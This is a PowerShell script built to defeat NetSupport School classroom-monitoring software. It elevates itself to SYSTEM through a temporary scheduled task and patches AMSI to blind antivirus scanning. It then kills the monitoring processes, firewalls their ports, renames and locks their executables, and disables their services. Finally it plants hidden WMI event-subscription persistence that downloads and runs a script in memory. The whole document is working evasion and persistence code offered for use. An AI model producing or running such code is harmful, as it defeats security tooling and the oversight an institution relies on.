$NSS_Processes = @("student", "nssstudent", "nsstray", "pcicfgui", "pcictl", "nsstray") | Sort-Object -Unique
$NSS_Ports = @(5405, 5406, 5421, 5422, 5423) | Sort-Object -Unique
$NSS_Paths = @(
    "C:\Program Files\NetSupport School",
    "C:\Program Files (x86)\NetSupport School",
    "C:\Program Files\NetSupport\Student",
    "${env:ProgramData}\NetSupport"
) | Where-Object { Test-Path $_ }

if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::System)) {
    $scheduledTaskAction = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$PSCommandPath`""
    $scheduledTaskPrincipal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest
    Register-ScheduledTask -TaskName "NSS-KE_Elevation" -Action $scheduledTaskAction -Principal $scheduledTaskPrincipal -Force | Out-Null
    Start-ScheduledTask -TaskName "NSS-KE_Elevation" | Out-Null
    Unregister-ScheduledTask -TaskName "NSS-KE_Elevation" -Confirm:$false | Out-Null
    exit
}

[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference = "SilentlyContinue"

function Invoke-NSSKill {
    $processes = Get-WmiObject Win32_Process | Where-Object { $NSS_Processes -contains $_.Name -replace "\.exe$","" }
    foreach ($proc in $processes) {
        try {
            Stop-Process -Id $proc.ProcessId -Force
            Write-Verbose "[TERMINATED] $($proc.Name) (PID: $($proc.ProcessId))" -Verbose
        } catch {}
    }
    foreach ($port in $NSS_Ports) {
        if (-not (Get-NetFirewallRule -DisplayName "NSS-KE_Block_$port" -ErrorAction SilentlyContinue)) {
            New-NetFirewallRule -DisplayName "NSS-KE_Block_$port" -Direction Inbound -Action Block -Protocol TCP -LocalPort $port | Out-Null
            New-NetFirewallRule -DisplayName "NSS-KE_Block_$port" -Direction Outbound -Action Block -Protocol TCP -LocalPort $port | Out-Null
            New-NetFirewallRule -DisplayName "NSS-KE_Block_UDP_$port" -Direction Inbound -Action Block -Protocol UDP -LocalPort $port | Out-Null
            New-NetFirewallRule -DisplayName "NSS-KE_Block_UDP_$port" -Direction Outbound -Action Block -Protocol UDP -LocalPort $port | Out-Null
        }
    }
    foreach ($path in $NSS_Paths) {
        Get-ChildItem -Path $path -Recurse -Include "*.exe" -ErrorAction SilentlyContinue | ForEach-Object {
            try {
                $newName = $_.FullName + ".disabled"
                if (-not (Test-Path $newName)) {
                    Move-Item $_.FullName $newName -Force
                    Write-Verbose "[DISABLED] $($_.FullName)" -Verbose
                }
                $acl = Get-Acl $newName
                $acl.SetAccessRuleProtection($true, $false)
                $acl | Set-Acl
            } catch {}
        }
    }
    Get-Service -DisplayName "*NetSupport*" -ErrorAction SilentlyContinue | Stop-Service -Force -PassThru | Set-Service -StartupType Disabled
}

function Install-NSSPersistence {
    $wmiEventFilterArgs = @{
        EventNamespace = 'root\subscription'
        Name = "NSS-KE_Filter"
        Query = "SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND (TargetInstance.Name LIKE '%student%' OR TargetInstance.Name LIKE '%nss%')"
        QueryLanguage = "WQL"
    }
    $filter = Set-WmiInstance -Namespace $wmiEventFilterArgs.EventNamespace -Class "__EventFilter" -Arguments $wmiEventFilterArgs

    $wmiEventConsumerArgs = @{
        Name = "NSS-KE_Consumer"
        CommandLineTemplate = "powershell.exe -NoP -NonI -W Hidden -Exec Bypass -C `"& {`$script = [ScriptBlock]::Create((New-Object Net.WebClient).DownloadString('http://127.0.0.1:8080/NSS-KE.ps1')); Invoke-Command -ScriptBlock `$script}`""
    }
    $consumer = Set-WmiInstance -Namespace $wmiEventFilterArgs.EventNamespace -Class "CommandLineEventConsumer" -Arguments $wmiEventConsumerArgs

    $wmiBindingArgs = @{
        Filter = $filter
        Consumer = $consumer
    }
    $binding = Set-WmiInstance -Namespace $wmiEventFilterArgs.EventNamespace -Class "__FilterToConsumerBinding" -Arguments $wmiBindingArgs
}

while ($true) {
    Invoke-NSSKill
    if (-not (Get-WmiObject -Query "SELECT * FROM __EventFilter WHERE Name='NSS-KE_Filter'" -ErrorAction SilentlyContinue)) {
        Install-NSSPersistence
    }
    Start-Sleep -Seconds 30
}
